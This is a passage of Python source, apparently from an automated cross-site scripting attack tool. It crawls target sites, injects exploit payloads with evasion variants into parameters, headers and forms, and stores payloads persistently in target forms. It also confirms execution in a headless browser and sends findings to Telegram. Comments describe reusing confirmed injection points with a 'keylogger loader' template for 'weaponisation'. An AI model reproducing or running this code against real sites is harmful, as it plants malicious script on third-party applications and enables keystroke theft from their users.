                    exploit = render_exploit(EXPLOIT[ctx], csp=csp)
                    data = {fld["name"]: _benign_value(fld) for fld in f["fields"]}
                    data[field["name"]] = exploit
                    exploit_url = None
                    if method == "get":
                        # The value lives in the URL, not on the server:
                        # record the URL carrying the exploit so the
                        # browser confirmation can load it.
                        parsed_action = up.urlparse(action)
                        aq = up.parse_qs(parsed_action.query,
                                         keep_blank_values=True)
                        for k, v in data.items():
                            aq[k] = [v]
                        exploit_url = up.urlunparse(parsed_action._replace(
                            query=up.urlencode(aq, doseq=True)))
                    try:
                        if method == "get":
                            await _fetch(client, "GET", action, params=data)
                        else:
                            await _fetch(client, "POST", action, data=data)
                    except Exception as e:
                        log.debug("stored exploit post failed %s: %s", action, e)
                    hits.append({"action": action, "context": ctx,
                                 "field": field["name"],
                                 "fields": [field["name"]],
                                 "page": listing_page, "method": method,
                                 "exploit_url": exploit_url})
    return hits


async def _probe_post_form(client, base, forms_by_page, csp):
    """Reflected XSS via POST form fields.

    For each POST form on every crawled page, POST the probe into one
    field at a time (others benign) and check the immediate response
    for context; on a hit, try the exploit variants the same way as
    _probe_param. Returns finding dicts of type "reflected_post".
    """
    findings = []
    for page_url, forms in forms_by_page.items():
        for f in forms:
            if f["method"] != "post":
                continue
            action = f["action"]
            for field in f["fields"]:
                probe = PROBE.replace("{rand}", _token())
                data = {fld["name"]: _benign_value(fld) for fld in f["fields"]}
                data[field["name"]] = probe
                try:
                    r = await _fetch(client, "POST", action, data=data)
                except Exception as e:
                    log.debug("post probe failed %s: %s", action, e)
                    continue
                # JSON response? Treat it as a JSON reflection (js_string
                # breakout) instead of the HTML-context flow below.
                data_j = _parse_json_body(r.text)
                if data_j is not None and _json_contains(data_j, probe):
                    base_payload = render_exploit(EXPLOIT["js_string"], csp=csp)
                    candidates = [("raw", base_payload, base_payload)] + \
                        evasion.variants(base_payload, "js_string")
                    found = None
                    for name, payload, match in candidates:
                        data2 = {fld["name"]: _benign_value(fld)
                                 for fld in f["fields"]}
                        data2[field["name"]] = payload
                        try:
                            r2 = await _fetch(client, "POST", action, data=data2)
                        except Exception as e:
                            log.debug("post json exploit probe failed %s: %s",
                                      action, e)
                            continue
                        data2j = _parse_json_body(r2.text)
                        if data2j is not None and _json_hit(name, match, data2j):
                            found = (name, payload)
                            break
                    if found:
                        name, payload = found
                        findings.append({"target": base, "type": "json_reflection",
                                         "param": field["name"],
                                         "context": "json_string",
                                         "url": action, "payload": payload,
                                         "evasion": name})
                    else:
                        findings.append({"target": base, "type": "json_reflection",
                                         "param": field["name"],
                                         "context": "json_string",
                                         "url": action, "payload": probe,
                                         "evasion": "probe-only"})
                    continue
                ctx = _detect_context(r.text, probe)
                if not ctx:
                    continue
                base_payload = render_exploit(EXPLOIT[ctx], csp=csp)
                candidates = [("raw", base_payload, base_payload)] + \
                    evasion.variants(base_payload, ctx)
                found = None
                for name, payload, match in candidates:
                    data2 = {fld["name"]: _benign_value(fld) for fld in f["fields"]}
                    data2[field["name"]] = payload
                    try:
                        r2 = await _fetch(client, "POST", action, data=data2)
                    except Exception as e:
                        log.debug("post exploit probe failed %s: %s", action, e)
                        continue
                    if _reflection_hit(name, match, r2.text):
                        found = (name, payload)
                        break
                if found:
                    name, payload = found
                    findings.append({"target": base, "type": "reflected_post",
                                     "param": field["name"], "context": ctx,
                                     "url": action, "payload": payload,
                                     "evasion": name})
                else:
                    findings.append({"target": base, "type": "reflected_post",
                                     "param": field["name"], "context": ctx,
                                     "url": action, "payload": probe,
                                     "evasion": "probe-only"})
    return findings


async def _goto_robust(page, url):
    """Load a URL, waiting for full load; fall back to
    domcontentloaded when load times out (slow third-party resources
    must not kill the check). Returns True when the page loaded
    either way, False when both attempts failed."""
    try:
        await page.goto(url, wait_until="load", timeout=BROWSER_TIMEOUT)
        return True
    except Exception:
        pass
    try:
        await page.goto(url, wait_until="domcontentloaded",
                        timeout=BROWSER_TIMEOUT)
        return True
    except Exception as e:
        log.debug("page load failed %s: %s", url, e)
        return False


async def _confirm_with_browser(browser, url, extra_headers=None):
    """Load the URL in the shared headless Chromium and check execution.

    Loads with wait_until="load" (falling back to domcontentloaded),
    then waits up to BROWSER_SETTLE_SECS for window.__hk to appear
    instead of a fixed sleep, and finally checks via page.evaluate.
    Waiting for the flag (rather than sleeping a fixed 1500ms) means
    slow pages get the time they need and fast pages return at once.
    extra_headers loads the URL in a fresh context with those headers
    (used for header-injection confirmation). Returns True/False, or
    None when the browser is unavailable or the check errored.
    """
    if browser is None:
        return None
    ctx = None
    page = None
    try:
        if extra_headers:
            ctx = await browser.new_context(extra_http_headers=extra_headers)
            page = await ctx.new_page()
        else:
            page = await browser.new_page()
        if not await _goto_robust(page, url):
            return None
        try:
            await page.wait_for_function(
                "() => !!window.__hk",
                timeout=int(BROWSER_SETTLE_SECS * 1000))
        except Exception:
            pass  # not fired (yet); fall through to the final check
        return bool(await page.evaluate("() => !!window.__hk"))
    except Exception as e:
        log.debug("browser confirmation failed %s: %s", url, e)
        return None
    finally:
        try:
            if page is not None:
                await page.close()
        except Exception:
            pass
        if ctx is not None:
            try:
                await ctx.close()
            except Exception:
                pass


def _taint_script(token):
    """The taint shim with the probe token substituted, or None when
    the shim file could not be loaded (DOM probing then falls back to
    the window.__hk execution check only)."""
    if not _TAINT_JS:
        return None
    return _TAINT_JS.replace('"__TAINT_TOKEN__"', json.dumps(token))


async def _read_taint_flows(page):
    """Return window.__taint_flows (a list) or [] when the shim did
    not run / recorded nothing."""
    try:
        flows = await page.evaluate("() => window.__taint_flows || []")
        return flows if isinstance(flows, list) else []
    except Exception:
        return []


def _classify_taint_flows(events, token):
    """Classify recorded taint events for one page load.

    events: list of {kind, name, value} from window.__taint_flows.
    A full flow needs a source read AND a later sink call carrying
    the same token. A sink event with no prior source read is
    sink-only, not a flow. Values are matched raw and after URL
    unquoting, so a percent-encoded source (e.g. location.hash)
    still correlates. Returns {"flow": bool, "sources": [...],
    "sinks": [...], "sink_only": bool}.
    """
    sources, sinks = [], []
    sink_only = False
    seen_source = False
    for e in events or []:
        if not isinstance(e, dict):
            continue
        value = e.get("value") or ""
        value = str(value)
        # the token may be percent-encoded in the recorded value
        # (e.g. a location.hash source), so check the decoded form
        # too before discarding the event
        if token not in value:
            try:
                if token not in up.unquote(value):
                    continue
            except Exception:
                continue
        name = e.get("name") or "?"
        if e.get("kind") == "source":
            if name not in sources:
                sources.append(name)
            seen_source = True
        elif e.get("kind") == "sink":
            if seen_source:
                if name not in sinks:
                    sinks.append(name)
            else:
                sink_only = True
    flow = bool(sources and sinks)
    return {"flow": flow, "sources": sources, "sinks": sinks,
            "sink_only": sink_only and not flow}


async def _dom_settle(page):
    """Wait for window.__hk (up to BROWSER_SETTLE_SECS) and return
    whether it fired. Used by the DOM probes so slow pages get the
    time they need and fast pages return at once."""
    try:
        await page.wait_for_function(
            "() => !!window.__hk",
            timeout=int(BROWSER_SETTLE_SECS * 1000))
    except Exception:
        pass
    try:
        return bool(await page.evaluate("() => !!window.__hk"))
    except Exception:
        return False


# Sinks that execute raw JS (not markup): a markup marker cannot fire
# there, so a flow into one of these gets a second probe with a bare
# JS marker matched to the sink (Round 6).
# Probe markers stay small (window.__hk=1) so URL length and taint
# correlation stay cheap. Confirmed DOM hits are reported as such;
# the operator re-uses the same parameter with any community/EXPLOIT
# template that carries {{EXFIL}} (the full keylogger loader) for
# weaponisation — the scanner does not auto-spray the keylogger into
# every DOM source during discovery.
_CODE_SINKS = frozenset({"eval", "Function", "setTimeout", "setInterval"})
_DOM_CODE_MARKER = "window.__hk=1"
# DOM HTML-context probe still uses a minimal onerror that sets the
# same confirmation flag the keylogger sets as its first statement.
_DOM_HTML_MARKER = '<img src=x onerror=window.__hk=1>' 


def _dom_finding(base, url, evasion, fired, flow):
    """Build a DOM finding dict from a probe result."""
    return {"target": base, "type": "dom", "context": "dom", "url": url,
            "evasion": evasion, "confirmed": True if fired else None,
            "dom_source": flow["sources"], "dom_sink": flow["sinks"]}


async def _dom_probe_page(browser, url, token):
    """Load one DOM probe URL in a fresh page with the taint shim.

    Returns (page, fired, flow): fired is whether window.__hk
    executed, flow is the classified taint result (an empty flow
    when the page could not be loaded). The caller owns the page
    and must close it (it may reuse the page for a code-sink
    re-probe first). Returns (None, False, empty flow) when the
    page could not be created at all.
    """
    empty = {"flow": False, "sources": [], "sinks": [], "sink_only": False}
    page = None
    try:
        page = await browser.new_page()
        script = _taint_script(token)
        if script:
            await page.add_init_script(script)
        if not await _goto_robust(page, url):
            return page, False, empty
        fired = await _dom_settle(page)
        flow = _classify_taint_flows(await _read_taint_flows(page), token)
        return page, fired, flow
    except Exception as e:
        log.debug("dom probe failed %s: %s", url, e)
        if page is not None:
            try:
                await page.close()
            except Exception:
                pass
        return None, False, empty


async def _probe_dom(browser, base, urls):
    """DOM XSS via the shared browser, with source-to-sink tracking.

    For a bounded set of crawled URLs (MAX_DOM_URLS, params first, plus
    the base URL): load each with the fragment set to a small marker
    payload (<img onerror setting window.__hk), and separately with the
    probe as a query value. A taint shim (taint.js, injected with
    page.add_init_script before load) records DOM sources that return
    the probe token and dangerous sinks that receive it. A finding is
    recorded when a source read AND a sink call carry the same token
    (a real source -> sink flow, with dom_source / dom_sink on the
    finding); a probe that merely appears in the DOM (e.g. via
    textContent) with no sink event is NOT a finding. The window.__hk
    execution check is kept: if the marker actually executes, that is
    still a confirmed finding (with the flow fields attached when a
    flow was also observed). When a flow reaches a code sink (eval,
    Function, setTimeout, setInterval) without the markup marker
    firing, the page is re-probed with a bare JS marker matched to
    the sink, which confirms execution there.
    """
    findings = []
    if browser is None:
        return findings

    async def _code_sink_reprobe(page, flow, reprobe_url):
        """Re-probe a code-sink flow with a bare JS marker. Returns a
        confirmed finding dict, or None when the sink is not a code
        sink or the marker did not execute."""
        if not flow["flow"]:
            return None
        if not any(s in _CODE_SINKS for s in flow["sinks"]):
            return None
        if not await _goto_robust(page, reprobe_url):
            return None
        if not await _dom_settle(page):
            return None
        return {"target": base, "type": "dom", "context": "dom",
                "url": reprobe_url, "evasion": "dom-code",
                "confirmed": True,
                "dom_source": flow["sources"],
                "dom_sink": flow["sinks"]}

    marker = '<img src=x onerror="window.__hk=1">'
    ranked = sorted(urls, key=lambda u: (0 if "?" in u else 1, u))
    candidates = ranked[:MAX_DOM_URLS]
    if base not in candidates:
        candidates = [base] + candidates[:max(MAX_DOM_URLS - 1, 0)]
    for url in candidates:
        # (a) fragment marker
        frag_url = up.urldefrag(url).url + "#" + up.quote(marker, safe="<>=\"'")
        page, fired, flow = await _dom_probe_page(browser, frag_url, marker)
        if page is not None:
            try:
                if fired or flow["flow"]:
                    findings.append(_dom_finding(base, frag_url, "raw",
                                                 fired, flow))
                if not fired:
                    reprobe_url = up.urldefrag(url).url + "#" + \
                        up.quote(_DOM_HTML_MARKER if True else _DOM_CODE_MARKER, safe="")
                    reprobe = await _code_sink_reprobe(page, flow, reprobe_url)
                    if reprobe:
                        findings.append(reprobe)
            finally:
                await page.close()
        # (b) query probe
        probe = PROBE.replace("{rand}", _token())
        parsed = up.urlparse(url)
        q = up.parse_qs(parsed.query, keep_blank_values=True)
        param = next(iter(q), "x")
        q[param] = [probe]
        qurl = up.urlunparse(parsed._replace(query=up.urlencode(q, doseq=True),
                                             fragment=""))
        page, fired, flow = await _dom_probe_page(browser, qurl, probe)
        if page is not None:
            try:
                if fired or flow["flow"]:
                    findings.append(_dom_finding(base, qurl, "raw",
                                                 fired, flow))
                if not fired:
                    rq = dict(q)
                    rq[param] = [_DOM_CODE_MARKER]
                    reprobe_url = up.urlunparse(
                        parsed._replace(
                            query=up.urlencode(rq, doseq=True),
                            fragment=""))
                    reprobe = await _code_sink_reprobe(page, flow, reprobe_url)
                    if reprobe:
                        findings.append(reprobe)
                # reflection alone (probe in the DOM, no sink event)
                # is NOT a finding any more
            finally:
                await page.close()
    return findings


def _normalise_base(target: str) -> str:
    """Add a scheme if missing and a trailing slash for a bare host,
    so the root is not crawled twice as both http://host and http://host/."""
    base = target if "://" in target else "http://" + target
    parsed = up.urlparse(base)
    if not parsed.path:
        base = up.urlunparse(parsed._replace(path="/"))
    return base


def _finding_message(f):
    """Build the Telegram report message for one finding."""
    confirmed = f.get("confirmed")
    if f["type"] == "blind":
        status = "📡 BLIND SENT (check inbox)"
    elif f.get("evasion") == "probe-only":
        status = "🔍 probe reflected (unconfirmed)"
    elif confirmed:
        status = "✅ CONFIRMED"
    elif confirmed is None:
        status = "⚠️ reflected"
    else:
        status = "❌ no-exec"
    msg = (f"<b>XSS {status}</b>\n"
           f"Target: <code>{telegram.esc(f['target'])}</code>\n"
           f"Type: {telegram.esc(f['type'])} "
           f"({telegram.esc(f.get('context') or '')})\n")
    if f.get("param"):
        msg += f"Param: <code>{telegram.esc(f['param'])}</code>\n"
    if f.get("header"):
        msg += f"Header: <code>{telegram.esc(f['header'])}</code>\n"
    if f.get("fields"):
        msg += f"Fields: <code>{telegram.esc(','.join(f['fields']))}</code>\n"
    if f.get("token"):
        msg += f"Token: <code>{telegram.esc(f['token'])}</code>\n"
    if f.get("dom_source"):
        msg += (f"DOM source: <code>"
                f"{telegram.esc(','.join(f['dom_source']))}</code>\n")
    if f.get("dom_sink"):
        msg += (f"DOM sink: <code>"
                f"{telegram.esc(','.join(f['dom_sink']))}</code>\n")
    if f.get("csp") and f["csp"].get("script_src"):
        msg += (f"CSP script-src: <code>"
                f"{telegram.esc(f['csp']['script_src'][:200])}</code>\n")
    msg += f"URL: {telegram.esc(f['url'][:900])}"
    if f.get("evasion"):
        msg += f"\nEvasion: <code>{telegram.esc(f['evasion'])}</code>"
    return msg


async def scan_target(target: str, sem: asyncio.Semaphore,
                      host_sems: dict):
    """
    Full pipeline for one target:
      crawl -> browser crawl -> enumerate params -> probe each
      (+ JSON) [reflected scope] -> header injection [reflected]
      -> stored-XSS -> reflected POST [reflected] -> DOM XSS
      -> confirm -> report.
    Which stages run is set by SCAN_TYPES (config): the default is
    stored + DOM only. Returns a list of findings dicts.
    """
    async with sem:
        findings = []
        base = _normalise_base(target)
        host = up.urlparse(base).netloc
        host_sem = host_sems.setdefault(host, asyncio.Semaphore(PER_HOST_CONCURRENCY))
        browser = None
        pw = None
        try:
            async with _client() as client:
                # 1. reachability + CSP detection
                try:
                    root = await _fetch(client, "GET", base)
                except Exception as e:
                    await telegram.send(f"❌ <b>UNREACHABLE</b>\n{telegram.esc(base)}\n"
                                        f"<code>{telegram.esc(e)}</code>")
                    return findings
                csp_info = _analyse_csp(root)
                csp = csp_info["restrictive"]

                # 2. static crawl (URLs + forms from every crawled page)
                async with host_sem:
                    urls, forms_by_page = await _crawl(client, base)
                urls.add(base)

                # 2.5 shared browser + browser crawl (JS-rendered content)
                browser, pw = await _launch_browser()
                if browser is not None:
                    await _browser_crawl(browser, base, urls, forms_by_page)

                # Community payloads, loaded once per target.
                community_payloads = load_community_payloads(COMMUNITY_PAYLOADS)

                # 3. enumerate params across discovered URLs, deduped by
                # (path, param); each job also knows the other params on
                # its URL (for the split-across-two-params variant).
                params_by_url = {}
                for u in urls:
                    parsed = up.urlparse(u)
                    params_by_url[u] = list(
                        up.parse_qs(parsed.query,
                                    keep_blank_values=True).keys()
                        )[:MAX_PARAMS_PER_URL]
                param_jobs = []
                seen_params = set()
                for u, params in params_by_url.items():
                    parsed = up.urlparse(u)
                    for p in params:
                        key = (parsed.path, p)
                        if key in seen_params:
                            continue
                        seen_params.add(key)
                        others = [x for x in params if x != p]
                        param_jobs.append((u, p, others))

                # 4. probe params (per-host throttled); a JSON probe runs
                # for a param only when the plain probe found no
                # reflected exploit (no context, or probe-only).
                # Reflected scope only (round 8): skipped unless
                # SCAN_TYPES includes "reflected".
                if "reflected" in SCAN_TYPES:
                    async def _one(u, p, others):
                        async with host_sem:
                            pres = await _probe_param(
                                client, u, p, csp, other_params=others,
                                community=community_payloads,
                                csp_info=csp_info)
                            jres = None
                            if pres is None or pres[0] is None or \
                                    pres[2] == "probe-only":
                                jres = await _probe_json(client, u, p, csp)
                            return pres, jres

                    results = await asyncio.gather(
                        *(_one(u, p, others) for u, p, others in param_jobs),
                        return_exceptions=True)
                    for (u, p, others), res in zip(param_jobs, results):
                        if isinstance(res, Exception):
                            log.warning("param probe failed %s %s: %s", u, p, res)
                            continue
                        if not res:
                            continue
                        pres, jres = res
                        if pres and pres[0] is not None:
                            ctx, exploit_url, evasion_used, blind = pres
                            findings.append({"target": base, "type": "reflected_param",
                                             "param": p, "context": ctx, "url": exploit_url,
                                             "evasion": evasion_used})
                            if blind:
                                findings.append({"target": base, "type": "blind",
                                                 "param": p, "context": ctx,
                                                 "url": blind["url"], "token": blind["token"],
                                                 "evasion": "sent"})
                        if jres and jres[0] is not None:
                            ctx, exploit_url, evasion_used, _blind = jres
                            findings.append({"target": base, "type": "json_reflection",
                                             "param": p, "context": ctx, "url": exploit_url,
                                             "evasion": evasion_used})

                # 5. header injection (reflected scope only, round 8)
                if "reflected" in SCAN_TYPES:
                    async with host_sem:
                        hdr, ctx, payload, evasion_used = await _probe_header(client, base, csp)
                    if hdr:
                        findings.append({"target": base, "type": "header_injection",
                                         "header": hdr, "context": ctx, "url": base,
                                         "payload": payload, "evasion": evasion_used})

                # 6. stored XSS (all crawled pages, render-traced)
                if "stored" in SCAN_TYPES and forms_by_page:
                    async with host_sem:
                        stored = await _probe_stored(client, forms_by_page, urls, csp)
                    for s in stored:
                        findings.append({"target": base, "type": "stored",
                                         "context": s["context"], "url": s["action"],
                                         "page": s["page"], "fields": s["fields"],
                                         "field": s["field"], "evasion": "raw",
                                         "method": s["method"],
                                         "exploit_url": s.get("exploit_url")})

                # 7. reflected POST params (+ JSON POST reflections)
                # Reflected scope only (round 8).
                if "reflected" in SCAN_TYPES and forms_by_page:
                    async with host_sem:
                        findings.extend(
                            await _probe_post_form(client, base, forms_by_page, csp))

            # 8. DOM probing + confirmation (shared browser)
            if "dom" in SCAN_TYPES and browser is not None:
                findings.extend(await _probe_dom(browser, base, urls))
            for f in findings:
                if f.get("evasion") == "probe-only":
                    f["confirmed"] = None
                    continue
                if f["type"] == "reflected_param":
                    f["confirmed"] = await _confirm_with_browser(browser, f["url"]) \
                        if browser is not None else None
                elif f["type"] == "header_injection":
                    f["confirmed"] = await _confirm_with_browser(
                        browser, f["url"],
                        extra_headers={f["header"]: f["payload"]}) \
                        if browser is not None else None
                elif f["type"] == "stored":
                    if f.get("method") == "get" and f.get("exploit_url"):
                        # GET forms keep the value in the URL, not on the
                        # server: confirm by loading the exploit URL, the
                        # same as a reflected param. Loading the bare
                        # listing page would never contain the exploit.
                        f["confirmed"] = await _confirm_with_browser(
                            browser, f["exploit_url"]) \
                            if browser is not None else None
                    else:
                        f["confirmed"] = await _confirm_with_browser(browser, f["page"]) \
                            if browser is not None else None
                elif f["type"] == "json_reflection":
                    if f.get("payload") is not None:
                        # POST-based: cannot be confirmed by loading a URL.
                        f["confirmed"] = None
                    else:
                        # Loading a JSON URL in the browser executes
                        # nothing, so a non-fire is inconclusive, not a
                        # "no-exec" verdict: it stays unconfirmed.
                        fired = await _confirm_with_browser(browser, f["url"]) \
                            if browser is not None else None
                        f["confirmed"] = True if fired else None
                else:
                    f.setdefault("confirmed", None)
        finally:
            if browser is not None:
                await browser.close()
            if pw is not None:
                await pw.stop()

        # 9. report — every finding carries the target's CSP analysis
        # so the report explains why a payload could or could not run.
        for f in findings:
            f.setdefault("csp", csp_info)
        for f in findings:
            await telegram.send(_finding_message(f))
        return findings
